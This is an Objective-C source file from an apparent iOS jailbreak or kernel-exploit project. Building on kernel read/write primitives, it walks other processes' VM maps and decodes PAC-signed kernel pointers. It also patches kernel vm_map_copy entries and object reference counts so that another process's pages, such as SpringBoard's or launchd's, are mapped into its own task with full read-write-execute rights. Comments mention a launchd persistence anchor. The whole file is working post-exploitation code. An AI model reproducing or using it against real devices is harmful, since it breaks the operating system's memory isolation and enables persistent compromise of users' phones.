//
//  vm.m
//  Cyanide
//
//  Created by seo on 3/29/26.
//
//  Parts of this file adapt Terminus code, which remains under GPL-3.0.
//  Copyright (C) 2026 Terminus contributors. Adapted since 2026-12-26.
//  See Cyanide/terminus/NOTICE-Terminus.txt.
//

#import <Foundation/Foundation.h>
#import "RemoteCall.h"
#import "vm.h"
#import "../kexploit/krw.h"
#import "../kexploit/offsets.h"
#import "../kexploit/kutils.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/terminus_backend.h"

#define VM_PAGE_PACKED_PTR_BITS                         31
#define VM_PAGE_PACKED_PTR_SHIFT                        6
#define VM_KERNEL_POINTER_SIGNIFICANT_BITS              38
#define PAGE_MASK_K         (PAGE_SIZE - 1ULL)

// iOS 27 (xnu-13432) 0x40-byte vm_map_entry layout. +0x28 is a 64-bit tagged
// object pointer (low 2 bits: 0 = direct vm_object*, 1 = kernel_object_default,
// 3 = submap; 0 = VM_OBJECT_NULL), NOT the legacy 31-bit packed page object.
// Kept local so the public VMEntryInfo API in VM.h is unchanged.
struct vm_map_entry27_raw {
    uint64_t lockAndPad;        // +0x00 vm_entry_lock (u32) + packed bits (u32)
    uint64_t next;              // +0x08
    uint64_t start;             // +0x10
    uint64_t end;               // +0x18
    uint32_t bitfields20;       // +0x20
    uint32_t atomicCtx24;       // +0x24 bit0 = vme_atomic
    uint64_t objectWord;        // +0x28 64-bit tagged object pointer
    uint64_t aliasOffset;       // +0x30 alias:12 | byteOffset:52
    uint32_t flags;             // +0x38 protection bits 4..6, maxprot bits 8..11
    uint16_t wiredCount;        // +0x3c
    uint16_t userWiredCount;    // +0x3e
};
_Static_assert(sizeof(struct vm_map_entry27_raw) == 0x40, "iOS 27 vm_map_entry size");

static bool vm_uses_27_entry_layout(void)
{
    return off_vm_map_hdr == 0x0 &&
           off_vm_map_entry_vme_object_or_delta == 0x28 &&
           off_vm_map_entry_vme_alias == 0x30;
}

// Decode a kernel pointer field in a 27.0 struct (entry next, named entry
// backing.copy, vm_map_copy first entry, or a tag-0 object word). Uses the
// project's decoder (39-bit window rebuild on iphone12 Terminus, xpaci on
// 0xfffffe wide-VA kernels) and tolerates an MTE tag in bits 63:56.
static uint64_t vm_decode_27_kernel_ptr(uint64_t raw)
{
    uint64_t decoded = kutils_decode_kernel_ptr(raw);
    if (is_kaddr_valid(decoded)) return decoded;
    uint64_t topByteFixed = (decoded & 0x00FFFFFFFFFFFFFFULL) | 0xFF00000000000000ULL;
    if (is_kaddr_valid(topByteFixed)) return topByteFixed;
    return decoded;
}

extern kern_return_t mach_vm_allocate(task_t task, mach_vm_address_t *addr, mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t addr, mach_vm_size_t size);
extern kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);

uint64_t vm_map_get_header(uint64_t vm_map_ptr)
{
    return vm_map_ptr + off_vm_map_hdr;
}

// Terminus H12 vm_map links are PAC-signed kernel pointers. xpaci alone can
// return only their low 40 bits (observed 0x8000000000 for
// 0xffffff8000000000), so decode with the Terminus 39-bit reconstruction.
static uint64_t vm_read_kernel_link(uint64_t addr)
{
    uint64_t raw = kread64(addr);
    uint64_t decoded = kutils_decode_kernel_ptr(raw);
    static int logged;
    if (terminus_backend_is_active() && logged < 8) {
        logged++;
        printf("[VM] link raw=%#llx decoded=%#llx at %#llx\n",
               raw, decoded, addr);
    }
    return decoded;
}

uint64_t vm_map_header_get_first_entry(uint64_t vm_header_ptr)
{
    return vm_read_kernel_link(vm_header_ptr + off_vm_map_header_links_next);
}

uint64_t vm_map_entry_get_next_entry(uint64_t vm_entry_ptr)
{
    return vm_read_kernel_link(vm_entry_ptr + off_vm_map_entry_links_next);
}

uint32_t vm_header_get_nentries(uint64_t vm_header_ptr)
{
    return kread32(vm_header_ptr + off_vm_map_header_nentries);
}

void vm_entry_get_range(uint64_t vm_entry_ptr, uint64_t *start_address_out, uint64_t *end_address_out)
{
    uint64_t range[2];
    kreadbuf(vm_entry_ptr + 0x10, &range[0], sizeof(range));
    if (start_address_out) *start_address_out = range[0];
    if (end_address_out) *end_address_out = range[1];
}

void vm_map_iterate_entries(uint64_t vm_map_ptr, void (^itBlock)(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop))
{
    uint64_t header = vm_map_get_header(vm_map_ptr);
    uint64_t entry = vm_map_header_get_first_entry(header);
    uint64_t numEntries = vm_header_get_nentries(header);

    if (vm_uses_27_entry_layout()) {
        // Circular list on 27: the list sentinel is the vm_map header itself.
        // Never pass it to itBlock as a vm_map_entry, and bound the walk
        // independently of nentries as well.
        for (int i = 0; i < 100000 && entry != 0; i++) {
            if (entry == vm_map_ptr || entry == header || !is_kaddr_valid(entry)) break;
            uint64_t start = 0, end = 0;
            vm_entry_get_range(entry, &start, &end);

            BOOL stop = NO;
            itBlock(start, end, entry, &stop);
            if (stop) break;

            uint64_t next = vm_map_entry_get_next_entry(entry);
            if (!next || next == entry || next == vm_map_ptr || next == header) break;
            entry = next;
        }
        return;
    }

    while (entry != 0 && numEntries > 0) {
        uint64_t start = 0, end = 0;
        vm_entry_get_range(entry, &start, &end);

        BOOL stop = NO;
        itBlock(start, end, entry, &stop);
        if (stop) break;

        entry = vm_map_entry_get_next_entry(entry);
        numEntries--;
    }
}

uint64_t vm_map_find_entry(uint64_t vm_map_ptr, uint64_t address)
{
    __block uint64_t found_entry = 0;
    vm_map_iterate_entries(vm_map_ptr, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (address >= start && address < end) {
            found_entry = entry;
            *stop = YES;
        }
    });
    return found_entry;
}

bool VM_PACKING_IS_BASE_RELATIVE(struct VmPackingParams *p)
{
    return (p->vmpp_bits + p->vmpp_shift) <= VM_KERNEL_POINTER_SIGNIFICANT_BITS;
}

uint64_t vm_unpack_pointer(uint64_t packed, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        int64_t addr = (int64_t)packed;
        addr <<= (64 - params->vmpp_bits);
        addr >>= (64 - params->vmpp_bits - params->vmpp_shift);
        return (uint64_t)addr;
    }
    if (packed)
    {
        return (packed << params->vmpp_shift) + params->vmpp_base;
    }
    return 0;
}

uint64_t vm_pack_pointer(uint64_t ptr, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        return ptr >> params->vmpp_shift;
    }
    if (ptr)
    {
        return (ptr - params->vmpp_base) >> params->vmpp_shift;
    }
    return 0;
}

uint64_t VME_OFFSET(uint64_t vme_offset_raw)
{
    return vme_offset_raw << 12;
}

struct VMObject vm_get_object(uint64_t map, uint64_t address)
{
    struct VMObject result = {0};
 
    uint64_t entryAddr = vm_map_find_entry(map, address);
    if (!entryAddr) {
        printf("[%s:%d] vm_map_find_entry failed\n", __FUNCTION__, __LINE__);
        return result;
    }

    if (vm_uses_27_entry_layout()) {
        struct vm_map_entry27_raw entry = {0};
        uint64_t errorsBefore = krw_op_error_count();
        kreadbuf(entryAddr, &entry, sizeof(entry));
        if (krw_op_error_count() != errorsBefore) {
            printf("[%s:%d] 27 entry read failed at %#llx\n", __FUNCTION__, __LINE__, (unsigned long long)entryAddr);
            return result;
        }
        uint64_t raw = entry.objectWord;
        if (raw == 0) {
            printf("[VM] VM_OBJECT_NULL entry=%#llx addr=%#llx (unfaulted anonymous)\n",
                   (unsigned long long)entryAddr, (unsigned long long)address);
            return result;
        }
        uint64_t tag = raw & 3ULL;
        if (tag != 0) {
            printf("[VM] non-object entry %#llx raw=%#llx tag=%llu (%s)\n",
                   (unsigned long long)entryAddr, (unsigned long long)raw, tag,
                   tag == 3 ? "submap" : (tag == 1 ? "kernel_object_default" : "unsupported"));
            return result;
        }
        uint64_t vmeObject = vm_decode_27_kernel_ptr(raw) & ~3ULL;
        if (!is_kaddr_valid(vmeObject)) {
            printf("[%s:%d] invalid 27 VM object 0x%llx (raw=%#llx) for user address 0x%llx\n",
                   __FUNCTION__, __LINE__, (unsigned long long)vmeObject,
                   (unsigned long long)raw, (unsigned long long)address);
            return result;
        }
        uint64_t objectOffs = entry.aliasOffset & ~0xfffULL;
        result.vmAddress    = address;
        result.address      = vmeObject;
        result.objectOffset = objectOffs;
        result.entryOffset  = address - entry.start + objectOffs;
        return result;
    }
 
    struct vm_map_entry entry = {0};
    kreadbuf(entryAddr, &entry, sizeof(struct vm_map_entry));
 
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
 
    uint32_t vme_object = entry.vme_object_or_delta;
    uint64_t vmeObject = vm_unpack_pointer((uint64_t)vme_object, &params);
    static int objectLogCount;
    if (terminus_backend_is_active() && objectLogCount < 8) {
        objectLogCount++;
        printf("[VM] object user=%#llx entry=%#llx range=[%#llx,%#llx) "
               "packed=%#x object=%#llx base=%#llx\n",
               address, entryAddr,
               (unsigned long long)entry.links.start,
               (unsigned long long)entry.links.end,
               vme_object, vmeObject, VM_MIN_KERNEL_ADDRESS);
    }
    if (!is_kaddr_valid(vmeObject)) {
        printf("[%s:%d] invalid VM object 0x%llx for user address 0x%llx\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)vmeObject,
               (unsigned long long)address);
        return result;
    }
 
    uint64_t vme_offset_raw = entry.vme_offset;
    uint64_t objectOffs = VME_OFFSET(vme_offset_raw);
 
    uint64_t entryOffs = address - entry.links.start + objectOffs;
 
    result.vmAddress    = address;
    result.address      = vmeObject;
    result.objectOffset = objectOffs;
    result.entryOffset  = entryOffs;
 
    return result;
}
 

static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject);

struct VMShmem vm_create_shmem_with_object(struct VMObject *object)
{
    return vm_create_shmem_with_object_len(object, PAGE_SIZE, true);
}

// As above, for `len` bytes (a page multiple) instead of one page.
// capToObject: keep the mapping inside the size the object reports. Off only
// for a caller that knows the range is valid from elsewhere: a vnode object
// can report far less than its file (SFUI.ttf: 16 KB for 8.3 MB) while every
// page of it faults in fine through the file's own mapping.
static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject)
{
    struct VMShmem shmem = {0};
    if (!object || !is_kaddr_valid(object->address)) {
        printf("[%s:%d] invalid VM object 0x%llx\n",
               __FUNCTION__, __LINE__,
               object ? (unsigned long long)object->address : 0);
        return shmem;
    }
    
    uint64_t objectSize = mach_vm_round_page(
        kread64(object->address + off_vm_object_vo_un1_vou_size));

    // The local region is scaffolding, not a copy. All that is ever mapped is a
    // single page, at object->entryOffset (see the mach_vm_map below) -- the
    // allocation only has to be long enough for the named entry's range to
    // contain that page. Sizing it to the whole remote object made mapping a
    // page of the dyld shared cache ask for an 8 GB local allocation, which
    // cannot be satisfied; that is why the launchd persistence anchor failed
    // every time on iOS 17 while SpringBoard, whose objects are small, worked.
    uint64_t roundedSize = mach_vm_round_page(object->entryOffset + len);
    if (capToObject && objectSize && roundedSize > objectSize) roundedSize = objectSize;
 
    mach_vm_address_t localAddr = 0;
    kern_return_t ret = mach_vm_allocate(mach_task_self_, &localAddr, roundedSize, VM_FLAGS_ANYWHERE);
    if (ret != KERN_SUCCESS) {
        // Should now be rare: the allocation is sized to the mapped page, not
        // the whole object. Keep the detail in case it ever fails again.
        printf("[%s:%d] mach_vm_allocate failed: %s (vmAddr=%#llx object=%#llx "
               "alloc=%#llx (object=%#llx) objectOffset=%#llx entryOffset=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret),
               (unsigned long long)object->vmAddress,
               (unsigned long long)object->address,
               (unsigned long long)roundedSize,
               (unsigned long long)objectSize,
               (unsigned long long)object->objectOffset,
               (unsigned long long)object->entryOffset);
        return shmem;
    }
 
    mach_port_t memoryObject = MACH_PORT_NULL;
    memory_object_size_t entrySize = roundedSize;
    ret = mach_make_memory_entry_64(mach_task_self_, &entrySize, (memory_object_offset_t)localAddr, VM_PROT_READ | VM_PROT_WRITE, &memoryObject, MACH_PORT_NULL);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_make_memory_entry_64 failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    // Each hop below feeds the next read and, ultimately, the ref_count bump
    // and the zone-element write at nextAddr. A failed read zero-fills, so an
    // unchecked chain would end in a write through a garbage pointer. Validate
    // every hop and back out (releasing the entry and the scaffolding) instead.
    uint64_t shmemNamedEntry = task_get_ipc_port_kobject(task_self(), memoryObject);
    if (!is_kaddr_valid(shmemNamedEntry)) {
        printf("[%s:%d] invalid named entry %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemNamedEntry);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    const bool is27 = vm_uses_27_entry_layout();
    uint64_t shmemVMCopyAddr = is27
        ? vm_decode_27_kernel_ptr(kread64(shmemNamedEntry + off_vm_named_entry_backing_copy))
        : kread64(shmemNamedEntry + off_vm_named_entry_backing_copy);
    if (!is_kaddr_valid(shmemVMCopyAddr)) {
        printf("[%s:%d] invalid backing copy %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemVMCopyAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    // vm_map_copy: +0x00 is the first entry link on 27. +0x20 is the copy's
    // size, not an entry pointer (old code read off_vm_named_entry_size here).
    uint64_t nextAddr        = is27
        ? vm_decode_27_kernel_ptr(kread64(shmemVMCopyAddr + 0x00))
        : kread64(shmemVMCopyAddr + off_vm_named_entry_size);
    if (!is_kaddr_valid(nextAddr)) {
        printf("[%s:%d] invalid copy entry %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }

    const size_t entryByteSize = is27 ? sizeof(struct vm_map_entry27_raw)
                                      : sizeof(struct vm_map_entry);
    uint8_t entryBuf[sizeof(struct vm_map_entry)] = {0};
    // A failed read zero-fills, and zeros pass the submap/kernel-object check
    // below -- then the patched copy would be written back over the real
    // entry. Bail out unless every read of the entry succeeded.
    uint64_t errorsBefore = krw_op_error_count();
    kreadbuf(nextAddr, entryBuf, entryByteSize);
    if (krw_op_error_count() != errorsBefore) {
        printf("[%s:%d] copy entry read failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }

    if (is27) {
        uint64_t raw = ((const struct vm_map_entry27_raw *)entryBuf)->objectWord;
        uint64_t copyObj = raw ? (vm_decode_27_kernel_ptr(raw) & ~3ULL) : 0;
        if (raw == 0 || (raw & 3ULL) != 0 || !is_kaddr_valid(copyObj)) {
            printf("[%s:%d] copy entry is not a normal vm_object raw=%#llx\n",
                   __FUNCTION__, __LINE__, (unsigned long long)raw);
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }
    } else {
        const struct vm_map_entry *entry = (const struct vm_map_entry *)entryBuf;
        if (entry->vme_kernel_object || entry->is_sub_map) {
            printf("[%s:%d] Entry cannot be a submap or kernel object\n", __FUNCTION__, __LINE__);
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }
    }

    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
    uint64_t packedPointer = is27 ? (object->address & ~3ULL)
                                  : vm_pack_pointer(object->address, &params);
 
    // Account for the extra reference the patched copy entry below is about to
    // hold on this object. The kernel keeps its page accounting in the same
    // 32-byte write window, so bump the count only while it is holding still --
    // see kadjust32_stable(). If it will not settle, back out instead of
    // guessing: a ref_count left too low frees the object out from under
    // whoever else has it mapped.
    if (!kadjust32_stable(object->address + off_vm_object_ref_count,
                          +1, NULL, NULL)) {
        printf("[%s:%d] refusing to map: ref_count at %#llx would not settle\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)(object->address + off_vm_object_ref_count));
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    
    if (is27) {
        uint64_t newObjectWord = packedPointer; // object->address & ~3ULL
        uint64_t oldAlias = ((const struct vm_map_entry27_raw *)entryBuf)->aliasOffset;
        uint64_t newAlias = (object->objectOffset & ~0xfffULL) | (oldAlias & 0xfffULL);
        memcpy(entryBuf + 0x28, &newObjectWord, sizeof(newObjectWord));
        memcpy(entryBuf + 0x30, &newAlias, sizeof(newAlias));
    } else {
        struct vm_map_entry *entry = (struct vm_map_entry *)entryBuf;
        entry->vme_object_or_delta = (uint32_t)packedPointer;
        entry->vme_offset = object->objectOffset;
    }

    if (!kwrite_zone_element(nextAddr, entryBuf, entryByteSize)) {
        // Don't map it. The reference taken above is deliberately KEPT: the
        // entry may already point at the object (partial write), and dropping
        // the reference could free the object under it. A leaked reference
        // is harmless; a missing one is a use-after-free.
        printf("[%s:%d] copy entry write failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    mach_vm_address_t mappedAddr = 0;
    vm_prot_t curProt = VM_PROT_ALL | VM_PROT_IS_MASK;
    vm_prot_t maxProt = VM_PROT_ALL | VM_PROT_IS_MASK;
 
    ret = mach_vm_map(mach_task_self_, &mappedAddr, len, 0,
                       VM_FLAGS_ANYWHERE, memoryObject,
                       (memory_object_offset_t)object->entryOffset,
                       FALSE, curProt, maxProt, VM_INHERIT_NONE);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_vm_map failed: %s (len=%#llx entryOffset=%#llx entry=%#llx object size=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret), (unsigned long long)len,
               (unsigned long long)object->entryOffset, (unsigned long long)roundedSize, (unsigned long long)objectSize);
        mappedAddr = 0;
    }
 
    ret = mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
    if (ret != KERN_SUCCESS)
        printf("[%s:%d] mach_vm_deallocate failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
 
    shmem.port          = (uint64_t)memoryObject;
    shmem.remoteAddress = object->vmAddress;
    shmem.localAddress  = (uint64_t)mappedAddr;
    shmem.used          = (mappedAddr != 0);
 
    return shmem;
}

struct VMShmem vm_map_remote_page(uint64_t vmMap, uint64_t address)
{
    struct VMShmem shmem = {0};
    struct VMObject vmObject = vm_get_object(vmMap, address);
    if (!vmObject.address)
    {
        printf("[%s:%d] Failed to get VM object for 0x%llx\n", __FUNCTION__, __LINE__, (unsigned long long)address);
        return shmem;
    }
 
    return vm_create_shmem_with_object(&vmObject);
}

// Entry facts for walking another task's map without re-searching it per
// page (vm_map_remote_page looks the address up from the first entry every
// time). NO when the entry can't be read.
bool vm_map_entry_info(uint64_t entryAddr, struct VMEntryInfo *out)
{
    if (!out || !is_kaddr_valid(entryAddr)) return false;
    uint64_t errorsBefore = krw_op_error_count();
    if (vm_uses_27_entry_layout()) {
        struct vm_map_entry27_raw entry = {0};
        kreadbuf(entryAddr, &entry, sizeof(entry));
        if (krw_op_error_count() != errorsBefore) return false;
        uint64_t raw = entry.objectWord;
        uint64_t tag = raw & 3ULL;
        out->start = entry.start;
        out->end = entry.end;
        out->isSubmap = (tag == 3);
        out->protection = (entry.flags >> 4) & 7;
        out->offset = entry.aliasOffset & ~0xfffULL;
        uint64_t obj = 0;
        if (raw != 0 && tag == 0) {
            obj = vm_decode_27_kernel_ptr(raw) & ~3ULL;
            if (!is_kaddr_valid(obj)) obj = 0;
        }
        out->object = obj;
        return true;
    }

    struct vm_map_entry entry = {0};
    kreadbuf(entryAddr, &entry, sizeof(entry));
    if (krw_op_error_count() != errorsBefore) return false;
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
    out->start = entry.links.start;
    out->end = entry.links.end;
    out->isSubmap = entry.is_sub_map;
    out->protection = (uint32_t)entry.protection;
    out->offset = VME_OFFSET(entry.vme_offset);
    out->object = entry.is_sub_map ? 0 : vm_unpack_pointer((uint64_t)entry.vme_object_or_delta, &params);
    if (out->object && !is_kaddr_valid(out->object)) out->object = 0;
    return true;
}

bool vm_map_entry_needs_fault(uint64_t vmMap, uint64_t address, uint32_t *out_prot)
{
    if (!vm_uses_27_entry_layout()) return false;
    uint64_t entryAddr = vm_map_find_entry(vmMap, address);
    if (!entryAddr) return false;

    uint64_t raw = 0;
    uint64_t errorsBefore = krw_op_error_count();
    kreadbuf(entryAddr + 0x28, &raw, sizeof(raw));
    if (krw_op_error_count() != errorsBefore) return false;
    if (raw != 0) return false; // object or submap tag present; nothing to fault

    if (out_prot) {
        uint32_t flags = 0;
        errorsBefore = krw_op_error_count();
        kreadbuf(entryAddr + 0x38, &flags, sizeof(flags));
        *out_prot = (krw_op_error_count() == errorsBefore) ? ((flags >> 4) & 7) : 0;
    }
    return true;
}

struct VMShmem vm_map_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    // Absolute object offset with a zero entry offset: the copy entry is
    // patched with vme_offset = objectOffset (0 here), so the mapping offset
    // alone selects the bytes.
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, true);
}

struct VMShmem vm_map_file_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, false);
}

void vm_shmem_release(struct VMShmem *shmem, uint64_t len)
{
    if (!shmem) return;
    if (shmem->localAddress) mach_vm_deallocate(mach_task_self_, (mach_vm_address_t)shmem->localAddress, len);
    if (shmem->port) mach_port_deallocate(mach_task_self_, (mach_port_name_t)shmem->port);
    memset(shmem, 0, sizeof(*shmem));
}

